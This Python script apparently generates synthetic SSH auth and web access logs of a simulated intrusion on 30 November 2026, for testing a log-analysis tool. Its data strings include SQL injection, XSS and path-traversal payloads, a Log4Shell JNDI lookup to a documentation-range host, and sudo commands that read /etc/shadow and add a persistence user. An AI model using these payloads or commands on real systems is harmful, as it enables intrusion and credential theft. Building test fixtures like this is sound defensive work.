"""Genera logs sintéticos con ataques conocidos, para probar la herramienta sin exponer un servidor.

Las IPs "atacantes" están en rangos reservados para documentación (RFC 5737:
192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), así nunca apuntan a una persona real.

Escenario (30 de noviembre de 2026):
- Tráfico normal de usuarios internos (10.0.0.0/24).
- 203.0.113.45 hace fuerza bruta contra 'deploy', ENTRA y ejecuta comandos con sudo. (incidente)
- 198.51.100.23 hace password spraying con usuarios comunes.
- 192.0.2.10 entra como root.
- 'practicante' falla la contraseña de sudo varias veces.
- 198.51.100.77 escanea la web con sqlmap y nikto; una inyección SQL responde 200.
- 203.0.113.99 enumera directorios con gobuster e intenta path traversal y Log4Shell.
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path

HOST = "condor-web"
MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def _syslog(ts: datetime, proc: str, msg: str) -> str:
    return f"{MON[ts.month - 1]} {ts.day:2d} {ts:%H:%M:%S} {HOST} {proc}: {msg}"


def _access(ts: datetime, ip: str, method: str, path: str, status: int, ua: str) -> str:
    return (f'{ip} - - [{ts.day:02d}/{MON[ts.month - 1]}/{ts.year}:{ts:%H:%M:%S} -0500] '
            f'"{method} {path} HTTP/1.1" {status} {random.randint(200, 9000)} "-" "{ua}"')


def generate(out_dir: Path, seed: int = 1) -> tuple[Path, Path]:
    random.seed(seed)
    day = datetime(2026, 11, 30)
    auth: list[tuple[datetime, str]] = []
    web: list[tuple[datetime, str]] = []

    def ssh(ts, ok, user, ip, method="password", invalid=False):
        pid = random.randint(1000, 9999)
        if ok:
            msg = f"Accepted {method} for {user} from {ip} port {random.randint(30000, 65000)} ssh2"
        else:
            msg = (f"Failed password for {'invalid user ' if invalid else ''}{user} from {ip} "
                   f"port {random.randint(30000, 65000)} ssh2")
        auth.append((ts, _syslog(ts, f"sshd[{pid}]", msg)))

    def sudo(ts, user, cmd, failed=0):
        if failed:
            msg = f"{user} : {failed} incorrect password attempts ; TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"
        else:
            msg = f"{user} : TTY=pts/1 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"
        auth.append((ts, _syslog(ts, "sudo", msg)))

    # tráfico normal
    for _ in range(40):
        ts = day + timedelta(hours=random.randint(7, 19), minutes=random.randint(0, 59), seconds=random.randint(0, 59))
        user = random.choice(["edinson", "marta", "deploy"])
        if random.random() < 0.1:
            ssh(ts, False, user, f"10.0.0.{random.randint(10, 40)}")
        ssh(ts + timedelta(seconds=5), True, user, f"10.0.0.{random.randint(10, 40)}", "publickey")
    sudo(day + timedelta(hours=9, minutes=3), "edinson", "/usr/bin/apt update")

    # incidente: fuerza bruta exitosa
    t = day + timedelta(hours=2, minutes=14)
    for i in range(48):
        ssh(t + timedelta(seconds=i * 4), False, "deploy", "203.0.113.45")
    t_in = t + timedelta(seconds=48 * 4 + 7)
    ssh(t_in, True, "deploy", "203.0.113.45")
    for j, cmd in enumerate(["/usr/bin/id", "/usr/bin/cat /etc/shadow", "/usr/bin/useradd -m -s /bin/bash soporte",
                             "/usr/bin/crontab -e"]):
        sudo(t_in + timedelta(minutes=2 + j * 3), "deploy", cmd)

    # password spraying
    t = day + timedelta(hours=4, minutes=40)
    for i, user in enumerate(["admin", "test", "oracle", "postgres", "ubuntu", "user", "git", "ftp", "pi", "guest"]):
        ssh(t + timedelta(seconds=i * 9), False, user, "198.51.100.23", invalid=user not in ("git",))

    # login como root y sudo fallido
    ssh(day + timedelta(hours=11, minutes=22), True, "root", "192.0.2.10")
    sudo(day + timedelta(hours=15, minutes=5), "practicante", "/bin/bash", failed=3)
    sudo(day + timedelta(hours=15, minutes=7), "practicante", "/bin/bash", failed=2)

    # tráfico web normal
    for _ in range(120):
        ts = day + timedelta(hours=random.randint(6, 22), minutes=random.randint(0, 59), seconds=random.randint(0, 59))
        path = random.choice(["/", "/productos", "/productos?cat=cerveza", "/contacto", "/static/app.css", "/img/logo.png"])
        web.append((ts, _access(ts, f"181.{random.randint(48, 63)}.{random.randint(0, 255)}.{random.randint(1, 254)}",
                                "GET", path, 200, "Mozilla/5.0 (Linux; Android 14) Chrome/131.0")))

    # sqlmap + nikto
    t = day + timedelta(hours=13, minutes=2)
    payloads = ["/productos?id=1%27%20OR%20%271%27%3D%271", "/productos?id=1%20UNION%20SELECT%20null,version()--",
                "/productos?id=1%20AND%20SLEEP(5)", "/productos?id=1%27%20UNION%20ALL%20SELECT%20table_name%20FROM"
                "%20information_schema.tables--"]
    for i, p in enumerate(payloads):
        web.append((t + timedelta(seconds=i * 3), _access(t + timedelta(seconds=i * 3), "198.51.100.77", "GET", p,
                                                          200 if i == 1 else 500, "sqlmap/1.8.11#stable (https://sqlmap.org)")))
    for i, p in enumerate(["/admin/", "/.git/config", "/phpinfo.php", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E"]):
        ts = t + timedelta(minutes=5, seconds=i)
        web.append((ts, _access(ts, "198.51.100.77", "GET", p, 404, "Mozilla/5.00 (Nikto/2.5.0)")))

    # gobuster + traversal + log4shell
    t = day + timedelta(hours=20, minutes=45)
    words = ["admin", "backup", "old", "test", "wp-admin", "api", "uploads", "config", "db", "dev", "logs", "tmp",
             "private", "server-status", "cgi-bin", "panel", "login", "shell", "secret", "data", "files", "include",
             "lib", "scripts", "vendor", "phpmyadmin", "mysql", "sql", "dump", "bak", "install", "setup", "debug"]
    for i, w in enumerate(words):
        ts = t + timedelta(milliseconds=i * 900)
        web.append((ts.replace(microsecond=0), _access(ts, "203.0.113.99", "GET", f"/{w}", 404, "gobuster/3.6")))
    ts = t + timedelta(minutes=2)
    web.append((ts, _access(ts, "203.0.113.99", "GET", "/download?file=..%2F..%2F..%2Fetc%2Fpasswd", 403, "curl/8.5.0")))
    ts = t + timedelta(minutes=3)
    web.append((ts, _access(ts, "203.0.113.99", "GET", "/", 200, "${jndi:ldap://203.0.113.99:1389/a}")))

    out_dir.mkdir(parents=True, exist_ok=True)
    auth_path, web_path = out_dir / "auth.log", out_dir / "access.log"
    auth_path.write_text("\n".join(line for _, line in sorted(auth, key=lambda x: x[0])) + "\n", encoding="utf-8")
    web_path.write_text("\n".join(line for _, line in sorted(web, key=lambda x: x[0])) + "\n", encoding="utf-8")
    return auth_path, web_path
